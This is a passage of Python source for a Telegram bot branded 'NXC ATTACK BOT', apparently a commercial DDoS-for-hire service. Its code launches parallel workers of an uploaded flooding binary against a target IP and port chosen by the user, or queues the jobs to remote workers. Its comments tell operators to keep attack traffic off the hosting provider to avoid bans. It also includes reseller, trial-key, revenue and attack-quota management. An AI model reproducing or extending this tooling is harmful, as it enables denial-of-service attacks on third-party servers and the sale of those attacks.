    if not os.access(NEO_PATH, os.X_OK):
        try:
            os.chmod(NEO_PATH, 0o755)
        except Exception:
            return False, "neo not executable"
    n = workers or max(1, min(8, int(duration) // 10 or 1))
    started = 0
    end_ts = time.time() + int(duration)
    with _neo_lock:
        for _ in range(n):
            try:
                p = subprocess.Popen(
                    [NEO_PATH, str(ip), str(port), str(int(duration))],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                )
                _neo_procs[p.pid] = {"proc": p, "end": end_ts}
                started += 1
            except Exception as e:
                logger.error(f"spawn failed: {e}")
    return started > 0, f"started {started} worker(s) for {duration}s"


def runner_status():
    with _neo_lock:
        alive = sum(1 for i in _neo_procs.values() if i["proc"].poll() is None)
    size = os.path.getsize(NEO_PATH) if os.path.exists(NEO_PATH) else 0
    if size <= 0:
        try:
            with open(BINARY_STORAGE_PATH, "rb") as _f:
                size = len(_f.read())
        except Exception:
            size = db_binary_size()
    online = workers_online()
    jobs_active = active_jobs_count()
    return {
        "neo": runner_neo_ready(),
        "size": size,
        "active": alive + jobs_active,
        "workers_online": len(online),
        "workers": [w["name"] for w in online][:10],
        "jobs": jobs_active,
        "pending": count_pending_jobs(),
        "mode": "local" if LOCAL_RUNNER else "worker",
    }


def trigger_attack(ip, port, duration, method, user_id=0):
    """Default: job queue me daalo, worker apne host se chalayega.
    LOCAL_RUNNER=1 ho to purane tarike se isi host pe (Railway pe mat karna)."""
    if LOCAL_RUNNER:
        ok, msg = runner_spawn(ip, port, duration, method)
        if ok:
            logger.info(f"local runner: {msg}")
        else:
            logger.error(f"local runner failed: {msg}")
        return ok, msg

    online = workers_online()
    if not online:
        return False, "no worker online"
    jid = enqueue_job(user_id, ip, port, duration, method)
    logger.info(f"queued {jid} for {len(online)} worker(s)")
    return True, f"queued {jid} -> {online[0]['name']}"


def stop_on_runner():
    if LOCAL_RUNNER:
        return _neo_kill_all()
    stopped = 0
    try:
        set_setting("worker_stop_at", str(time.time()))
    except Exception as e:
        logger.error(f"stop flag: {e}")
    try:
        conn = _wdb()
        cur = conn.execute("UPDATE jobs SET status='stopped', finished=? WHERE status='running'",
                           (time.time(),))
        stopped = cur.rowcount
        conn.execute("UPDATE jobs SET status='cancelled', finished=? WHERE status='pending'",
                     (time.time(),))
        conn.commit()
        conn.close()
    except Exception as e:
        logger.error(f"stop jobs: {e}")
    return stopped


def update_yml_file(token, repo_name, ip, port, duration, method):
    """Kept for compatibility: no workflow is ever written."""
    ok, _ = trigger_attack(ip, port, duration, method)
    return ok


def instant_stop_all_jobs(token, repo_name):
    """Kept for compatibility."""
    return stop_on_runner()


def get_main_keyboard(user_id):

    keyboard = []

    # ── Row 1: Attack | Stop ─────────────────────────────────────────
    keyboard.append([
        KeyboardButton("⚔️ 𝗔𝗧𝗧𝗔𝗖𝗞"),
        KeyboardButton("⛔ 𝐒𝐓𝐎𝐏 𝐀𝐓𝐓𝐀𝐂𝐊")
    ])

    # ── Row 2: Status | Access ────────────────────────────────────────
    keyboard.append([
        KeyboardButton("📡 𝗦𝗧𝗔𝗧𝗨𝗦"),
        KeyboardButton("🔑 𝗠𝗬 𝗔𝗖𝗖𝗘𝗦𝗦")
    ])

    # ── Row 3: History | Referral ─────────────────────────────────────
    keyboard.append([
        KeyboardButton("📜 𝗛𝗜𝗦𝗧𝗢𝗥𝗬"),
        KeyboardButton("🎁 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟")
    ])

    # ── Admin / Owner extra rows ──────────────────────────────────────
    if is_owner(user_id) or is_admin(user_id):
        keyboard.append([
            KeyboardButton("👥 𝗨𝗦𝗘𝗥𝗦"),
            KeyboardButton("⚙️ 𝗦𝗘𝗧𝗧𝗜𝗡𝗚𝗦")
        ])
        keyboard.append([
            KeyboardButton("📈 𝗦𝗧𝗔𝗧𝗦"),
            KeyboardButton("📋 𝗟𝗢𝗚𝗦")
        ])

    if is_owner(user_id):
        keyboard.append([
            KeyboardButton("👑 𝗢𝗪𝗡𝗘𝗥"),
            KeyboardButton("🖥️ 𝗥𝗨𝗡𝗡𝗘𝗥")
        ])

    # ── Help ───────────────────────────────────────────────────────────
    keyboard.append([KeyboardButton("❓ 𝗛𝗘𝗟𝗣")])

    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)


def get_duration_keyboard():
    keyboard = [
        # Row 1 — Short
        [
            KeyboardButton("⚡ 30s"),
            KeyboardButton("⚡ 60s"),
            KeyboardButton("⚡ 90s"),
        ],
        # Row 2 — Medium
        [
            KeyboardButton("🔥 120s"),
            KeyboardButton("🔥 180s"),
        ],
        # Row 3 — Long
        [
            KeyboardButton("💥 300s"),
        ],
        # Row 4 — Back
        [KeyboardButton("« Back")],
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_user_management_keyboard():

    keyboard = [
        [KeyboardButton("➕ Add User"), KeyboardButton("➖ Remove User")],
        [KeyboardButton("🔍 Search Users"), KeyboardButton("🚫 Ban User")],
        [KeyboardButton("✅ Unban User"), KeyboardButton("📋 Users List")],
        [KeyboardButton("⏳ Pending Requests"), KeyboardButton("🔑 Generate Trial")],
        [KeyboardButton("📤 Export Users"), KeyboardButton("📥 Import Users")],
        [KeyboardButton("« Back")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_owner_panel_keyboard():

    keyboard = [
        [KeyboardButton("👑 Add Owner"), KeyboardButton("🗑️ Remove Owner")],
        [KeyboardButton("💰 Add Reseller"), KeyboardButton("🗑️ Remove Reseller")],
        [KeyboardButton("📋 Owners List"), KeyboardButton("💰 Resellers List")],
        [KeyboardButton("📢 Broadcast"), KeyboardButton("📤 Upload Binary")],
        [KeyboardButton("💾 Backup Database"), KeyboardButton("♻️ Restore Database")],
        [KeyboardButton("💵 Revenue Report"), KeyboardButton("🎯 Set User Limit")],
        [KeyboardButton("« Back")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_bot_settings_keyboard():

    keyboard = [
        [KeyboardButton("🔧 Toggle Maintenance"), KeyboardButton("⏱️ Set Cooldown")],
        [KeyboardButton("🎯 Set Max Attacks"), KeyboardButton("🚀 Max Concurrent")],
        [KeyboardButton("🚫 Auto-Ban Threshold"), KeyboardButton("💬 Welcome Message")],
        [KeyboardButton("⏰ Rate Limit"), KeyboardButton("🎁 Referral Bonus")],
        [KeyboardButton("🧹 Cleanup Settings"), KeyboardButton("🎨 Attack Methods")],
        [KeyboardButton("« Back")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_token_management_keyboard():

    keyboard = [
        [KeyboardButton("📤 Upload Binary"), KeyboardButton("🖥️ Runner Status")],
        [KeyboardButton("🛑 Stop All"), KeyboardButton("🏥 Check Health")],
        [KeyboardButton("« Back")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_statistics_keyboard():

    keyboard = [
        [KeyboardButton("📊 Attack Stats"), KeyboardButton("👥 User Stats")],
        [KeyboardButton("💰 Revenue Report"), KeyboardButton("🔥 Top Users")],
        [KeyboardButton("🎯 Success Rate"), KeyboardButton("🖥️ Server Performance")],
        [KeyboardButton("« Back")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_cancel_keyboard():

    return ReplyKeyboardMarkup([[KeyboardButton("« Back")]], resize_keyboard=True)



async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):

    user_id = update.effective_user.id
    

    if is_user_banned(user_id):
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('SELECT ban_reason FROM users WHERE user_id = ?', (user_id,))
        reason = cursor.fetchone()
        conn.close()
        
        await update.message.reply_text(
            f"╔══════════════════════╗\n"
            f"║  🚫 𝗔𝗖𝗖𝗘𝗦𝗦 𝗕𝗟𝗢𝗖𝗞𝗘𝗗  🚫  ║\n"
            f"╚══════════════════════╝\n\n"
            f"Your account has been banned.\n"
            f"**Reason ›** {reason[0] if reason else 'No reason provided'}\n\n"
            f"Contact admin to appeal."
        )
        return
    

    maintenance = int(get_setting('maintenance_mode', '0'))
    if maintenance and not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text(
            "🔧 **MAINTENANCE MODE**\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Bot is under maintenance.\n"
            "Please wait until it's back."
        )
        return
    

    if not can_user_attack(user_id):

        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('SELECT user_id FROM pending_users WHERE user_id = ?', (user_id,))
        if not cursor.fetchone():
            cursor.execute('''
                INSERT INTO pending_users (user_id, username, request_date)
                VALUES (?, ?, ?)
            ''', (user_id, update.effective_user.username or f"user_{user_id}", 
                  datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
            conn.commit()
            

            cursor.execute('SELECT user_id FROM users WHERE role IN ("primary_owner", "owner")')
            owners = cursor.fetchall()
            for owner in owners:
                try:
                    await context.bot.send_message(
                        chat_id=owner[0],
                        text=f"🔥 **NEW ACCESS REQUEST**\n━━━━━━━━━━━━━━━━━━━━\n"
                             f"User: @{update.effective_user.username or 'No username'}\n"
                             f"ID: `{user_id}`\nUse User Management to approve"
                    )
                except:
                    pass
        
        conn.close()
        
        await update.message.reply_text(
            "╔══════════════════════╗\n"
            "║  📋 𝗥𝗘𝗤𝗨𝗘𝗦𝗧 𝗦𝗘𝗡𝗧  📋   ║\n"
            "╚══════════════════════╝\n\n"
            "Your access request has been sent.\n"
            "Please wait for admin approval.\n\n"
            f"🆔 **Your ID ›** `{user_id}`"
        )
        return
    

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT role FROM users WHERE user_id = ?', (user_id,))
    result = cursor.fetchone()
    conn.close()
    
    if result:
        role = result[0]
        role_display = {
            'primary_owner': '👑 PRIMARY OWNER',
            'owner': '👑 OWNER',
            'limited_owner': '👑 LIMITED OWNER',
            'admin': '🛡️ ADMIN',
            'reseller': '💰 RESELLER',
            'user': '👤 USER'
        }.get(role, '👤 USER')
    else:
        role_display = '👤 USER'
    
    user_limit = get_user_attack_limit(user_id)
    user_count = get_user_attack_count(user_id)
    remaining = user_limit - user_count
    
    welcome_msg = get_setting('welcome_message', 'Welcome to the Bot! 🚀')
    
    status_text = "🟢 ONLINE" if len(current_attacks) == 0 else f"🔴 BUSY ({len(current_attacks)} active)"
    bar_filled = min(10, int((user_count / max(user_limit, 1)) * 10))
    usage_bar = "🟩" * bar_filled + "⬛" * (10 - bar_filled)

    message = (
        f"╔══════════════════════╗\n"
        f"║    ⚡ 𝗡𝗫𝗖 𝗔𝗧𝗧𝗔𝗖𝗞 𝗕𝗢𝗧    ║\n"
        f"╚══════════════════════╝\n\n"
        f"👤 **Role ›** {role_display}\n"
        f"📶 **Status ›** {status_text}\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 **Attacks Used:** {user_count}/{user_limit}\n"
        f"{usage_bar}\n"
        f"⚡ **Remaining:** {remaining}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"Select an option below 👇"
    )
    
    reply_markup = get_main_keyboard(user_id)
    await update.message.reply_text(message, reply_markup=reply_markup)
    
    log_activity(user_id, "start_command", "User started bot")

async def handle_button_press(update: Update, context: ContextTypes.DEFAULT_TYPE):

    user_id = update.effective_user.id
    text = update.message.text
    

    if is_user_banned(user_id) and text not in ("❓ HELP", "❓ Help", "❓Help"):
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('SELECT ban_reason FROM users WHERE user_id = ?', (user_id,))
        reason = cursor.fetchone()
        conn.close()
        
        await update.message.reply_text(
            f"🚫 **YOU ARE BANNED**\n"
            f"Reason: {reason[0] if reason else 'No reason provided'}"
        )
        return
    

    if text in ("« Back to Main Menu", "« Back"):
        if user_id in temp_data:
            del temp_data[user_id]
        await start(update, context)
        return
    

    if text in ("⚔️ ATTACK", "🎯 Launch Attack", "⚔️ 𝗔𝗧𝗧𝗔𝗖𝗞"):
        await launch_attack_start(update, context, user_id)
    elif text in ("■ CHECK STATUS", "📡 IP PANEL", "📊 Check Status", "📡 𝗦𝗧𝗔𝗧𝗨𝗦"):
        await check_status(update, user_id)
    elif text in ("❌ STOP ATTACK", "🛑 Stop Attack", "⛔ 𝐒𝐓𝐎𝐏 𝐀𝐓𝐓𝐀𝐂𝐊"):
        await stop_attack_handler(update, context, user_id)
    elif text in ("📜 Attack History", "📜 𝗛𝗜𝗦𝗧𝗢𝗥𝗬"):
        await show_attack_history(update, user_id)
    elif text in ("🎁 Referral System", "🎁 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟"):
        await show_referral_system(update, user_id)
    elif text in ("🔑 MY ACCESS", "🔐 My Access", "📝 My Profile", "🔑 𝗠𝗬 𝗔𝗖𝗖𝗘𝗦𝗦"):
        await show_my_profile(update, user_id)
    

    elif text in ("👥 User Management", "👥 𝗨𝗦𝗘𝗥𝗦"):
        await show_user_management(update, user_id)
    elif text == "➕ Add User":
        await add_user_start(update, user_id)
    elif text == "➖ Remove User":
        await remove_user_start(update, user_id)
    elif text == "🔍 Search Users":
        await search_users_start(update, user_id)
    elif text == "🚫 Ban User":
        await ban_user_start(update, user_id)
    elif text == "✅ Unban User":
        await unban_user_start(update, user_id)
    elif text == "📋 Users List":
        await show_users_list(update, user_id)
    elif text == "⏳ Pending Requests":
        await show_pending_requests(update, user_id)
    elif text == "🔑 Generate Trial":
        await generate_trial_start(update, user_id)
    elif text == "📤 Export Users":
        await export_users_handler(update, user_id)
    elif text == "📥 Import Users":
        await import_users_start(update, user_id)
    

    elif text in ("⚙️ Bot Settings", "⚙️ 𝗦𝗘𝗧𝗧𝗜𝗡𝗚𝗦"):
        await show_bot_settings(update, user_id)
    elif text == "🔧 Toggle Maintenance":
        await toggle_maintenance(update, user_id)
    elif text == "🎨 Attack Methods":
        await show_attack_methods(update, user_id)
    

    elif text in ("👑 Owner Panel", "👑 𝗢𝗪𝗡𝗘𝗥"):
        await show_owner_panel(update, user_id)
    elif text == "💾 Backup Database":
        await backup_database_handler(update, user_id)
    elif text == "♻️ Restore Database":
        await restore_database_start(update, user_id)
    elif text == "💵 Revenue Report":
        await show_revenue_report(update, user_id)
    elif text == "🎯 Set User Limit":
        await set_user_limit_start(update, user_id)
    elif text == "📢 Broadcast":
        await broadcast_start(update, user_id)
    elif text == "📤 Upload Binary":
        await upload_binary_start(update, user_id)
    elif text == "👑 Add Owner":
        await add_owner_start(update, user_id)
    elif text == "🗑️ Remove Owner":
        await remove_owner_start(update, user_id)
    elif text == "💰 Add Reseller":
        await add_reseller_start(update, user_id)
    elif text == "💰 Resellers List":
        await show_resellers_list(update, user_id)
    elif text == "📋 Owners List":
        await show_owners_list(update, user_id)
    

    elif text == "⏱️ Set Cooldown":
        await set_cooldown_start(update, user_id)
    elif text == "🎯 Set Max Attacks":
        await set_max_attacks_start(update, user_id)
    elif text == "🚀 Max Concurrent":
        await set_max_concurrent_start(update, user_id)
    elif text == "🚫 Auto-Ban Threshold":
        await set_auto_ban_start(update, user_id)
    elif text == "💬 Welcome Message":
        await set_welcome_message_start(update, user_id)
    elif text == "⏰ Rate Limit":
        await set_rate_limit_start(update, user_id)
    elif text == "🎁 Referral Bonus":
        await set_referral_bonus_start(update, user_id)
    elif text == "🧹 Cleanup Settings":
        await show_cleanup_settings(update, user_id)
    

    elif text in ("🖥️ 𝗥𝗨𝗡𝗡𝗘𝗥", "🔧 𝗧𝗢𝗞𝗘𝗡𝗦", "🔑 Token Management"):
        await show_token_management(update, user_id)
    elif text == "🖥️ Runner Status":
        await list_tokens_handler(update, user_id)
    elif text == "🛑 Stop All":
        await stop_all_runner_handler(update, user_id)
    elif text == "🏥 Check Health":
        await check_token_health_handler(update, user_id)
    

    elif text in ("📈 Statistics", "📈 𝗦𝗧𝗔𝗧𝗦"):
        await show_statistics_menu(update, user_id)
    elif text == "📊 Attack Stats":
        await show_attack_statistics(update, user_id)
    elif text == "👥 User Stats":
        await show_user_statistics(update, user_id)
    

    elif text in ("📋 Activity Logs", "📋 𝗟𝗢𝗚𝗦"):
        await show_activity_logs(update, user_id)
    

    elif text in ("❓ HELP", "❓ Help", "❓Help", "❓ 𝗛𝗘𝗟𝗣"):
        await show_help(update, user_id)
    

    else:
        await handle_text_input(update, context, user_id, text)



async def launch_attack_start(update: Update, context: ContextTypes.DEFAULT_TYPE, user_id):

    can_start, message = can_start_attack(user_id)
    if not can_start:
        await update.message.reply_text(message)
        return

    if not runner_neo_ready():
        await update.message.reply_text("❌ **BINARY MISSING**\nOwner: Owner Panel → 📤 Upload Binary.")
        return

    if not LOCAL_RUNNER and not workers_online():
        await update.message.reply_text(
            "⚠️ **NO WORKER ONLINE**\n"
            "Railway se attack traffic nahi jata (account ban na ho isliye).\n"
            "Apne VPS / PC / Termux pe `worker.py` chalao, phir Attack dabao.")
        return

    temp_data[user_id] = {"step": "attack_ip"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "╔══════════════════════╗\n"
        "║  ⚔️  𝗟𝗔𝗨𝗡𝗖𝗛 𝗔𝗧𝗧𝗔𝗖𝗞  ⚔️   ║\n"
        "╚══════════════════════╝\n\n"
        "📍 **Step 1 / 3 — Target IP**\n\n"
        "Send the target IP address:\n"
        "Example: `192.168.1.1`",
        reply_markup=reply_markup
    )

async def check_status(update: Update, user_id):

    if not current_attacks:
        await update.message.reply_text(
            "╔══════════════════════╗\n"
            "║  📡 𝗦𝗬𝗦𝗧𝗘𝗠 𝗦𝗧𝗔𝗧𝗨𝗦  📡   ║\n"
            "╚══════════════════════╝\n\n"
            "🟢 **Status ›** No active attacks\n"
            "✅ Servers are idle.\n\n"
            "Use ⚔️ 𝗔𝗧𝗧𝗔𝗖𝗞 to launch one."
        )
        return
    
    message = (
        "╔══════════════════════╗\n"
        "║  🔴 𝗔𝗖𝗧𝗜𝗩𝗘 𝗔𝗧𝗧𝗔𝗖𝗞𝗦  🔴   ║\n"
        "╚══════════════════════╝\n\n"
    )
    for attack_id, attack in current_attacks.items():
        elapsed = int(time.time() - attack['start_time'])
        remaining = max(0, int(attack['estimated_end_time'] - time.time()))
        pct = min(100, int((elapsed / max(attack['time'], 1)) * 100))
        bar_f = int(pct / 10)
        bar = "🟥" * bar_f + "⬜" * (10 - bar_f)
        message += (
            f"🎯 **Target ›** `{attack['ip']}:{attack['port']}`\n"
            f"⚡ **Method ›** `{attack['method']}`\n"
            f"⏱️ **Elapsed ›** {elapsed}s\n"
            f"⏳ **Remaining ›** {remaining}s\n"
            f"{bar} {pct}%\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
        )
    
    await update.message.reply_text(message)

async def stop_attack_handler(update: Update, context: ContextTypes.DEFAULT_TYPE, user_id):

    if not current_attacks:
        await update.message.reply_text(
            "╔══════════════════════╗\n"
            "║  ✅ 𝗡𝗢 𝗔𝗖𝗧𝗜𝗩𝗘 𝗔𝗧𝗧𝗔𝗖𝗞𝗦  ✅  ║\n"
            "╚══════════════════════╝\n\n"
            "No attacks are currently running.\nUse ⚔️ 𝗔𝗧𝗧𝗔𝗖𝗞 to launch one."
        )
        return
    
    keyboard = []
    for attack_id, attack in current_attacks.items():
        keyboard.append([InlineKeyboardButton(
            f"⛔ Stop → {attack['ip']}:{attack['port']}",
            callback_data=f"stop_attack_{attack_id}"
        )])
    keyboard.append([InlineKeyboardButton("⛔ 𝐒𝐓𝐎𝐏 𝐀𝐋𝐋 𝐀𝐓𝐓𝐀𝐂𝐊𝐒", callback_data="stop_all_attacks")])
    keyboard.append([InlineKeyboardButton("« Back", callback_data="cancel_operation")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text(
        "╔══════════════════════╗\n"
        "║  ⛔ 𝐒𝐓𝐎𝐏 𝐀𝐓𝐓𝐀𝐂𝐊  ⛔  ║\n"
        "╚══════════════════════╝\n\n"
        "Select the attack to stop:",
        reply_markup=reply_markup
    )

async def show_attack_history(update: Update, user_id):

    history = get_user_attack_history(user_id, 10)
    
    if not history:
        await update.message.reply_text("📜 **NO ATTACK HISTORY**\nYou haven't performed any attacks yet.")
        return
    
    message = "📜 **YOUR ATTACK HISTORY**\n━━━━━━━━━━━━━━━━━━━━\n\n"
    for i, (ip, port, duration, method, start_time, status, success_rate) in enumerate(history, 1):
        date = datetime.fromtimestamp(start_time).strftime("%Y-%m-%d %H:%M")
        message += (
            f"{i}. **Attack on {date}**\n"
            f"   🌐 Target: `{ip}:{port}`\n"
            f"   ⚡ Method: {method}\n"
            f"   ⏱️ Duration: {duration}s\n"
            f"   📊 Status: {status}\n"
            f"   ✅ Success: {success_rate:.1f}%\n\n"
        )
    
    await update.message.reply_text(message)



async def show_referral_system(update: Update, user_id):
    """Show referral system"""
    stats = get_referral_stats(user_id)
    bonus_days = get_setting('referral_bonus_days', '3')
    
    message = (
        f"🎁 **REFERRAL SYSTEM**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"📝 **Your Referral Code:**\n`{stats['referral_code']}`\n\n"
        f"📊 **Your Stats:**\n"
        f"• Total Referrals: {stats['total_referrals']}\n"
        f"• Bonus Days Earned: {stats['bonus_days_earned']}\n\n"
        f"💡 **How it works:**\n"
        f"Share your referral code with friends.\n"
        f"When they use your code, you get {bonus_days} bonus days!\n\n"
        f"To use a referral code, send:\n"
        f"`/redeem CODE`"
    )
    
    await update.message.reply_text(message)



async def show_my_profile(update: Update, user_id):

    user_info = get_user_info(user_id)
    
    if not user_info:
        await update.message.reply_text("❌ **USER NOT FOUND**")
        return
    
    (uid, username, role, expiry, banned, ban_reason, added_by, added_date, 
     custom_limit, failed_attacks, ref_code, referred_by, total_attacks) = user_info
    
    role_display = {
        'primary_owner': '👑 PRIMARY OWNER',
        'owner': '👑 OWNER',
        'limited_owner': '👑 LIMITED OWNER',
        'admin': '🛡️ ADMIN',
        'reseller': '💰 RESELLER',
        'user': '👤 USER'
    }.get(role, '👤 USER')
    
    if expiry == "LIFETIME":
        expiry_display = "♾️ Lifetime"
    else:
        try:
            expiry_time = float(expiry)
            expiry_date = datetime.fromtimestamp(expiry_time).strftime("%Y-%m-%d %H:%M")
            expiry_display = expiry_date
        except:
            expiry_display = "Unknown"
    
    user_limit = get_user_attack_limit(user_id)
    remaining = user_limit - total_attacks
    
    bar_f2 = min(10, int((total_attacks / max(user_limit, 1)) * 10))
    usage_bar2 = "🟩" * bar_f2 + "⬛" * (10 - bar_f2)
    message = (
        f"╔══════════════════════╗\n"
        f"║  🔑 𝗠𝗬 𝗔𝗖𝗖𝗘𝗦𝗦 𝗣𝗥𝗢𝗙𝗜𝗟𝗘  🔑  ║\n"
        f"╚══════════════════════╝\n\n"
        f"👤 **User ›** @{username}\n"
        f"🆔 **ID ›** `{uid}`\n"
        f"🏆 **Role ›** {role_display}\n"
        f"📅 **Expires ›** {expiry_display}\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 **Limit ›** {user_limit}\n"
        f"✅ **Used ›** {total_attacks}\n"
        f"{usage_bar2}\n"
        f"⚡ **Remaining ›** {remaining}\n"
        f"❌ **Failed ›** {failed_attacks}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"🎁 **Referral ›** `{ref_code}`\n"
        f"📆 **Joined ›** {added_date}"
    )
    
    if banned:
        message += f"\n\n🚫 **BANNED**\nReason: {ban_reason or 'No reason'}"
    
    await update.message.reply_text(message)



async def show_user_management(update: Update, user_id):

    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    message = (
        "👥 **USER MANAGEMENT**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Manage users, approvals, and more\n\n"
        "Select an option below:"
    )
    
    reply_markup = get_user_management_keyboard()
    await update.message.reply_text(message, reply_markup=reply_markup)

async def add_user_start(update: Update, user_id):

    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "add_user_id"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "➕ **ADD USER - STEP 1/2**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the user ID to add:\n\n"
        "Example: `123456789`",
        reply_markup=reply_markup
    )

async def remove_user_start(update: Update, user_id):
    """Start remove user process"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "remove_user_id"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "➖ **REMOVE USER**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the user ID to remove:\n\n"
        "Example: `123456789`",
        reply_markup=reply_markup
    )

async def search_users_start(update: Update, user_id):
    """Start user search"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "search_users"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "🔍 **SEARCH USERS**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send user ID or username to search:\n\n"
        "Example: `123456789` or `john`",
        reply_markup=reply_markup
    )

async def ban_user_start(update: Update, user_id):
    """Start ban user process"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "ban_user_id"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "🚫 **BAN USER - STEP 1/2**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the user ID to ban:\n\n"
        "Example: `123456789`",
        reply_markup=reply_markup
    )

async def unban_user_start(update: Update, user_id):
    """Start unban user process"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "unban_user_id"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "✅ **UNBAN USER**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the user ID to unban:\n\n"
        "Example: `123456789`",
        reply_markup=reply_markup
    )

async def show_users_list(update: Update, user_id):
    """Show list of all users"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT user_id, username, role, total_attacks, banned FROM users LIMIT 50')
    users = cursor.fetchall()
    conn.close()
    
    if not users:
        await update.message.reply_text("📭 **NO USERS FOUND**")
        return
    
    message = "📋 **USERS LIST** (First 50)\n━━━━━━━━━━━━━━━━━━━━\n\n"
    for uid, uname, role, attacks, banned in users:
        ban_icon = "🚫" if banned else "✅"
        message += f"{ban_icon} `{uid}` - @{uname} ({role}) - {attacks} attacks\n"
    
    await update.message.reply_text(message)

async def show_pending_requests(update: Update, user_id):
    """Show pending access requests"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT user_id, username, request_date FROM pending_users')
    pending = cursor.fetchall()
    conn.close()
    
    if not pending:
        await update.message.reply_text("✅ **NO PENDING REQUESTS**")
        return
    
    message = "⏳ **PENDING REQUESTS**\n━━━━━━━━━━━━━━━━━━━━\n\n"
    for uid, uname, req_date in pending:
        message += f"• `{uid}` - @{uname}\n  Requested: {req_date}\n\n"
    
    await update.message.reply_text(message)

async def generate_trial_start(update: Update, user_id):
    """Start trial key generation"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    keyboard = [
        [InlineKeyboardButton("6 Hours", callback_data="trial_6"),
         InlineKeyboardButton("12 Hours", callback_data="trial_12"),
         InlineKeyboardButton("24 Hours", callback_data="trial_24")],
        [InlineKeyboardButton("48 Hours", callback_data="trial_48"),
         InlineKeyboardButton("72 Hours", callback_data="trial_72")],
        [InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "🔑 **GENERATE TRIAL KEY**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Select trial duration:",
        reply_markup=reply_markup
    )

async def export_users_handler(update: Update, user_id):
    """Export users to CSV"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    await update.message.reply_text("📤 **EXPORTING USERS...**")
    
    try:
        filename = export_users_csv()
        with open(filename, 'rb') as f:
            await update.message.reply_document(document=f, filename=filename)
        os.remove(filename)
        log_activity(user_id, "export_users", f"Exported users to {filename}")
    except Exception as e:
        await update.message.reply_text(f"❌ **ERROR**\n{str(e)}")

async def import_users_start(update: Update, user_id):
    """Start import users process"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "import_users"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "📥 **IMPORT USERS**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send CSV file with columns:\n"
        "UserID, Username, Role, Expiry\n\n"
        "Example format:\n"
        "123456789,john,user,LIFETIME",
        reply_markup=reply_markup
    )

# ==================== BOT SETTINGS HANDLERS ====================

async def show_bot_settings(update: Update, user_id):
    """Show bot settings menu"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    maintenance = int(get_setting('maintenance_mode', '0'))
    cooldown = get_setting('cooldown_duration', '40')
